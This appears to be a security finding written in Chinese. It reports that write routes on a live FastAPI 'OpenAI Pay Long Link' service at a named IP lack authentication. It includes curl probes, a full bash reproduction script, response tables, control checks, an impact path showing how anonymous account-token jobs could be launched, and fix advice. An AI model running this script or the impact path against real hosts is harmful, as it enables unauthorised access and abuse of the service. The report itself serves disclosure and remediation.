# OpenAI Pay Long Link :8790 —— 提链写路由族整体漏挂鉴权（8 条 start/upi 零凭据直达业务层）

> 实例：`http://46.232.249.199:8790`（2026-11-11 20:0x UTC 实测）。以下正文用 `<host>:8790` 占位，换目标只改 host。
> 同目标另见 id 27748（只读 54 路由 + 运行态，low）与 id 27750（/default-proxies.json 代理凭据，medium）。
> **本条是写面**：read-only 那条明确写了「不能登录、不给会话」，本条证明的是**能匿名驱动真实提链任务**，两者不可互相替代。

---

## 0. 判据一句话

零凭据 POST 空体 / 非法类型体到 start/upi 路由族，返回 **422(schema) / 400(业务校验) / 200(业务 JSON)** 而非 401/403；同时同站已知挂鉴权的路由仍返回 401 + `WWW-Authenticate` → 判「该路由族没有挂 security 依赖」成立，而不是「参数写错了」。

**为什么 422 是强判据**：FastAPI 中 `Security(...)` / `Depends` 依赖在 request body 解析**之前**执行。能拿到 pydantic 的 422 字段级错误，说明请求链上根本没有安全依赖。401 缺失不是因为参数不对，是因为门不存在。

---

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 网络 | 目标 HTTP 明文高位端口可达（本族工具站常挂 8xxx：8001/8002/8003/8100/8200/8610/8788/8790/8792/38003） |
| 凭据 | **零**：不要 Cookie、不要 Authorization、不要 accessToken、不要 cdkCode、不要 proxy 参数 |
| 请求体 | 只要 `{}` 或类型不匹配的非法体（如 `{"accessToken":[]}` / `{"start_url":[]}`） |
| 强制直连 | `curl --noproxy '*'` 或 python `urllib.request.ProxyHandler({})`。走 mitm 代理会被改写/不录制，是这类判定最常见的假阴性 |
| 节奏 | 串行，单发间隔 ≥1.2s；这是一台在生产跑任务的机器，不要并发压 |
| 形态指纹 | 响应为 FastAPI 默认错误壳 `{"detail":...}`；`/openapi.json` 可取；`/docs`、`/redoc` 常同时开放 |

---

## 2. 第 0 步：拿接口蓝图（1 发）

```bash
H=http://<host>:8790
curl -sS --noproxy '*' -D hdr_openapi.txt -o openapi.json \
     -w '%{http_code} %{content_type} %{size_download}\n' "$H/openapi.json"
# 命中：200 / application/json / 36,709B
```

```python
# 通用自检：这套断言对任何 FastAPI 目标都成立，不限于本产品
import json
d = json.load(open('openapi.json'))
paths = d.get('paths', {})
verbs = {'get','post','put','patch','delete','options','head'}
ops = sum(1 for v in paths.values() for m in v if m.lower() in verbs)
declared = sorted(p for p, v in paths.items()
                  if any('security' in op for op in v.values() if isinstance(op, dict)))
print('openapi =', d.get('openapi'))
print('title   =', d['info'].get('title'), d['info'].get('version'))
print('paths   =', len(paths), ' operations =', ops)
print('schemes =', list(d.get('components', {}).get('securitySchemes', {})))
print('declared=', declared)
print('undeclared paths =', len(paths) - len(declared))
```

本实例结果：

- `openapi 3.1.0`，`title=OpenAI Pay Long Link`，`version=0.1.0`
- `paths=54`，`operations=56`
- `securitySchemes` 只有 `{"HTTPBasic":{"type":"http","scheme":"basic"}}`，**无全局 security**
- 仅 **6 个 operation** 声明 security：
  `GET /admin`、`GET /api/admin/cdks`、`POST /api/admin/cdks`、`PATCH /api/admin/cdks/{code}`、`GET /api/pluu-raw/captures`、`GET /api/pluu-raw/jobs`
- 其余 **50 个 operation 无 security 声明**

写路由的 schema 细节（这两个点决定了后面怎么打最省事）：

- `POST /api/long-link/start`：`requestBody.required=true`，schema `$ref=LongLinkRequest`，`required=["accessToken"]`；另有 23 个带 default 的可选字段（`cdkCode` / `proxy` / `stripe_publishable_key` / `billing_country` / `route_strategy` / `concurrency` / `max_attempts` / `proxy_pool_a` / `proxy_pool_b` / …）→ 空体必然 422，且 422 会把 `accessToken` 这个名字吐出来。
- `POST /api/pluu-raw/start`：**openapi 里连 requestBody 都没声明**，`operationId=pluu_raw_start_api_pluu_raw_start_post` → 空体能一直问到业务层自己抛的 400。
- `/api/v1` 下只有 `/api/v1/upi` 与 `/api/v1/upi/stream` 两条（**不存在** `/api/v1/ideal`，别硬猜）。

---

## 3. 第 1 步：写路由矩阵（核心，8 条）

一条一条打，每条只发空体 / 非法类型体。下表 `[status / bytes]` 是**该实例实测值**，换实例时数值会有漂移，但**状态码语义**应当稳定。

| # | 请求 | 体 | 实测 | 说明 |
|---|---|---|---|---|
| 1 | `POST /api/long-link/start` | `{}` | **422 / 94B** | `{"detail":[{"type":"missing","loc":["body","accessToken"],"msg":"Field required","input":{}}]}`，直接交出必填字段名 |
| 2 | `POST /api/long-link/start` | `{"accessToken":[]}` | **422 / 114B** | `string_type` / `Input should be a valid string` —— 二次确认无鉴权前置 |
| 3 | `POST /api/pluu-raw/start` | `{}` | **400 / 105B** | `{"detail":"需要 1 到 10 个 access token；支持 eyJ、整段 JSON、邮箱/手机号/备注-----AT"}`，进入业务参数校验并交出批量上限与入参格式 |
| 4 | `POST /api/pluu-raw/start` | `{"start_url":[]}` | **400 / 105B** | 与 #3 **逐字节相同** → 无类型门、无鉴权门，直接落业务校验 |
| 5 | `POST /api/v1/upi` | `{}` | **200 / 125B** | `{"ok":false,"reason":"empty-token","retryable":false,"message":"未提供 token","request_id":"bd9b6ac5f683","duration_ms":1}` —— 200 而非 401，进入支付 handler |
| 6 | `POST /api/v1/upi/stream` | `{}` | **200 / 452B** `text/event-stream` | SSE `hello` 帧：`{"request_id":"409b65e7abd9","pool_keep":20,"pool_max":100,"queue_length":0,"inflight":0,"capacity":1,"pool_checkout":520,"pool_provider":520,"proxy_mode":"IN_INR_payload_JP_checkout_IN_provider_auth_dynamic_sid","flow_mode":"single_checkout_inner_retry"}`；随后 `done` 帧 `reason=empty-token` |
| 7 | `POST /api/run-154864-style/start` | `{}` | **400 / 105B** | 同 #3 的 access token 提示，属同一 start 族 |
| 8 | `POST /api/run-ideal-style/start` | `{}` | **400 / 47B** | `{"detail":"需要至少 1 个 access token。"}` |
| 9 | `POST /api/user/long-link/start` | `{}` | **422 / 94B** | 同 #1，`accessToken` missing |
| 10 | `POST /api/long-link` | `{}` | **422 / 94B** | 旧路径别名，同一 schema，**同样漏挂**（改名/加前缀不等于加了鉴权） |

#1–#4、#7–#10 共 8 条写路由，全部无 401、无 `WWW-Authenticate`，请求直达 pydantic schema 校验或业务参数解析层。

---

## 4. 第 2 步：阳性对照（这一步不做，结论不成立）

```bash
curl -sS --noproxy '*' -D - "http://<host>:8790/api/pluu-raw/jobs"
# → 401 / 37B / www-authenticate: Basic
#   {"detail":"Admin login is required."}

curl -sS --noproxy '*' -X POST "http://<host>:8790/api/upi-zero-link" \
     -H 'Content-Type: application/json' -d '{}'
# → 401 / 30B
#   {"detail":"API key required."}
```

两条对照的意义不同，缺一不可：

1. `GET /api/pluu-raw/jobs` —— openapi **声明了** HTTPBasic，服务端确实拦。证明"文档里写了 security 就会生效"。
2. `POST /api/upi-zero-link` —— openapi **没声明** security，但实现层自己挂了 API Key 门，返回 401。

第 2 条尤其关键：它排除了「本服务在实现层统一放行」这种解释 —— 同站确实存在"未声明 security 但实际有门"的路由，而 start 族不属于这一类。**缺的不是参数，是鉴权本身。**

---

## 5. 第 3 步：只读佐证（把"漏挂"和"影响"连起来）

```bash
curl -sS --noproxy '*' "http://<host>:8790/api/user/long-link/runs?limit=3"
# → 200 / 1,981B  {"ok":true,"items":[{...} x3]}
#   字段：run_id / status / done / created_at / started_at / log_path / log_url /
#         debug_url / long_url / ok / flow_type / error
#   本实例 3/3 status=error、long_url 全空、log_path=/app/logs/<run_id>.ndjson

curl -sS --noproxy '*' "http://<host>:8790/api/pluu-raw/load"
# → 200 / 6,163B / 78 字段
#   lifetime_code_success=853 / lifetime_code_failed=1147 / lifetime_token_attempted=2000
#   lifetime_success_rate=42.6 / effective_success_rate=58.0
#   worker_count=12 / job_max_parallel=12 / channel_max=32
#   proxy_pair_capacity=520 / checkout_proxy_count=520 / provider_proxy_count=520
#   running_jobs=0 / online_count=1
```

这两条把「启动面缺鉴权」变成一条完整匿名链：**枚举运行记录（含 log_url/debug_url）→ 读农场产能与代理池规模 → 直接调用 start 族**。都不需要任何凭据。

---

## 6. 影响与定级依据

- 该农场的**唯一业务前置是 `accessToken`**（OpenAI/ChatGPT 账号令牌），平台侧凭据一道都没有。任何持有**一个**有效 accessToken 的匿名者即可：
  - `POST /api/pluu-raw/start` 一次提交 **1–10 个 token 批量**启动真实提链；
  - 或 `POST /api/long-link/start` 驱动单条提链，并可控制 `proxy_pool_a/b`、`route_strategy`、`concurrency`、`max_attempts`；
  - 消耗 **520 组** checkout/provider 代理与 **32 路** channel 配额，并生成真实支付长链。
- 与同站 CDK 有效性 oracle 串联，可形成「**验证 CDK → 直接启动提链 → 读运行结果**」的完整匿名链。
- `POST /api/v1/upi/stream` 的 `hello` 帧额外泄露队列容量、代理池尺寸、`proxy_mode` / `flow_mode` 内部编排字符串 —— 这部分属运行态信息泄露，附带在本条内，不单列。
- **定 high 而非 critical**：本轮严格未提交任何真实 accessToken / cdkCode / proxy / url，未实际启动 job（runs 仍 3/3 error、`running_jobs=0`）。已证明的是「鉴权控制整体缺失且业务层可达」，**不是**「已完成一次真实提链」。

---

## 7. 完整复现脚本

```bash
#!/usr/bin/env bash
# 用法: bash openai_pay_long_link_write_matrix.sh http://<host>:8790
set -u
H="${1:?usage: $0 http://host:8790}"
C=(-sS --noproxy '*' -m 15)
U=(-H 'User-Agent: Mozilla/5.0')
sleep_t=1.3

hit() { printf '%-46s %s\n' "$1" "$2"; }

echo "== 0) openapi =="
curl "${C[@]}" "${U[@]}" -o openapi.json -w 'GET /openapi.json  -> %{http_code} %{size_download}B\n' "$H/openapi.json"
python3 - <<'EOF'
import json
d=json.load(open('openapi.json')); p=d.get('paths',{})
v={'get','post','put','patch','delete'}
print('  title=', d['info'].get('title'), d['info'].get('version'),
      'paths=', len(p), 'ops=', sum(1 for x in p.values() for m in x if m.lower() in v),
      'schemes=', list(d.get('components',{}).get('securitySchemes',{})))
print('  declared=', sorted(k for k,x in p.items() if any('security' in o for o in x.values() if isinstance(o,dict))))
EOF

echo "== 1) 写路由矩阵（只发空体/非法类型体）=="
post() { # $1=path  $2=body  $3=label
  sleep "$sleep_t"
  local out code size
  out=$(curl "${C[@]}" "${U[@]}" -o /tmp/b.$$ -w '%{http_code} %{size_download}' \
        -X POST "$H$1" -H 'Content-Type: application/json' --data "$2")
  code=${out% *}; size=${out#* }
  printf '%-42s %-22s -> %s %sB\n' "$1" "$3" "$code" "$size"
  head -c 200 /tmp/b.$$; echo; rm -f /tmp/b.$$
}

post /api/long-link/start          '{}'                  'long-link(start) empty'
post /api/long-link/start          '{"accessToken":[]}'  'long-link(start) bad-type'
post /api/pluu-raw/start           '{}'                  'pluu-raw(start) empty'
post /api/pluu-raw/start           '{"start_url":[]}'    'pluu-raw(start) bad-type'
post /api/v1/upi                   '{}'                  'upi empty'
post /api/v1/upi/stream            '{}'                  'upi stream empty'
post /api/run-154864-style/start   '{}'                  'style start empty'
post /api/run-ideal-style/start    '{}'                  'ideal-style start empty'
post /api/user/long-link/start     '{}'                  'user long-link start empty'
post /api/long-link                '{}'                  'legacy long-link empty'

echo "== 2) 阳性对照（必须 401）=="
sleep "$sleep_t"
curl "${C[@]}" "${U[@]}" -o /dev/null -w 'GET  /api/pluu-raw/jobs  -> %{http_code} %{size_download}B\n' "$H/api/pluu-raw/jobs"
sleep "$sleep_t"
post /api/upi-zero-link '{}' 'upi-zero-link (expect 401)'

echo "== 3) 只读佐证 =="
sleep "$sleep_t"
curl "${C[@]}" "${U[@]}" -o runs.json -w 'GET /api/user/long-link/runs?limit=3 -> %{http_code} %{size_download}B\n' "$H/api/user/long-link/runs?limit=3"
sleep "$sleep_t"
curl "${C[@]}" "${U[@]}" -o load.json -w 'GET /api/pluu-raw/load -> %{http_code} %{size_download}B\n' "$H/api/pluu-raw/load"
python3 - <<'EOF'
import json
try:
    l=json.load(open('load.json'))
    print('  running_jobs=', l.get('running_jobs'), 'worker_count=', l.get('worker_count'),
          'channel_max=', l.get('channel_max'), 'proxy_pair_capacity=', l.get('proxy_pair_capacity'),
          'lifetime_code_success=', l.get('lifetime_code_success'))
except Exception as e: print('  load.json parse:', e)
EOF
```

**读表判据**

- `422` 带 `loc=["body","..."]` → schema 校验层，**无 security 依赖**（最强）
- `400` 带中文业务提示 → 业务参数校验层，**无 security 依赖**
- `200` 带 `{"ok":false,"reason":"empty-token"}` → 业务 handler，**无鉴权**
- 对照组 `401` + `WWW-Authenticate` / `API key required` → 说明这台机器的鉴权机制本身是好的
- 若 start 族出现 `401` → 该实例已修或前置了统一网关，本条不适用

---

## 8. 失败常见原因（逐条排除）

| 现象 | 原因 / 处置 |
|---|---|
| 所有路径 401 | 该实例已修，或有统一前置网关；**不是**本条。判据必须是「start 族 422/400/200 **且** 对照路由 401」三态差分 |
| `/openapi.json` 404 | 未开 docs。试 `/api/openapi.json`、`/v1/openapi.json`、`/docs`、`/redoc`、`/api/docs` |
| 拿到 403 / 空包 / 响应被改写 | 走了 mitm 代理。改 `--noproxy '*'`；平台代理需 Basic 时裸 `--proxy` 会 407 |
| 拿到 200 但是一份 SPA HTML | 打到了前端静态站点，不是 API 端口。同宿主高位端口需逐个指纹（看 `content-type: application/json` 与 `{"detail":...}` 壳） |
| `POST /api/long-link/start` 404 | 版本不同（路由名带随机数字的 `run-154864-style` 之类就是版本快照）。先从 openapi 里**取实际路径**，不要猜 |
| 只拿到静态 openapi，start 族全 401 | 只能降级为 info-expose，**不可**按"匿名写"定级。必须有一次真实的 422/400/200 回显 |
| 422 的 `loc` 里出现 `["header",...]` 或 `["query",...]` | 该路由要求 header/query 参数，但**仍需确认是否有 security**；看 openapi 里有没有 `security` 声明再下结论 |
| 数值与本文不一致（路径数、字节数） | 该站会热更新。**每轮重新采集 openapi**，不要套用本条的 54/56 这类计数 |

---

## 9. 纪律与边界

- 只发 **GET** 与 **空体 / 非法类型体 POST**。绝不提交真实 `accessToken`、`cdkCode`、cookie、代理参数或任何能成功构造的请求体。
- 不启动任务、不跟随或打开任何支付长链、不让目标向 Stripe / 代理服务商等第三方发起请求。
- 本轮 15 发全部止步于"业务层可达"这一步。**"能匿名进去"和"跑了一个真实任务"是两件事，报告里必须分开写。**
- `POST /api/v1/upi/stream` 会建立 SSE 长连接，记得 `-m` 设超时，别把连接挂住。

---

## 10. 修复建议

1. 给 start/upi 整个 router 一次性挂依赖：`APIRouter(dependencies=[Depends(require_admin_or_cdk)])`，别逐条挂（逐条挂正是本次漏挂的成因）。
2. 加启动自检：遍历 `app.routes`，凡不在公开白名单内且未绑定 security 依赖的，直接 fail-fast 拒绝启动。
3. 把 `/openapi.json`、`/docs`、`/redoc` 在生产环境关掉或加鉴权（`FastAPI(openapi_url=None, docs_url=None, redoc_url=None)`）。
4. `accessToken` 属于用户敏感凭据，启动接口应改为服务端签发的一次性会话，不要接受客户端直传账号令牌。
5. `/api/v1/upi/stream` 的 `hello` 帧去掉 `proxy_mode` / `flow_mode` / `pool_*` 等内部编排字段。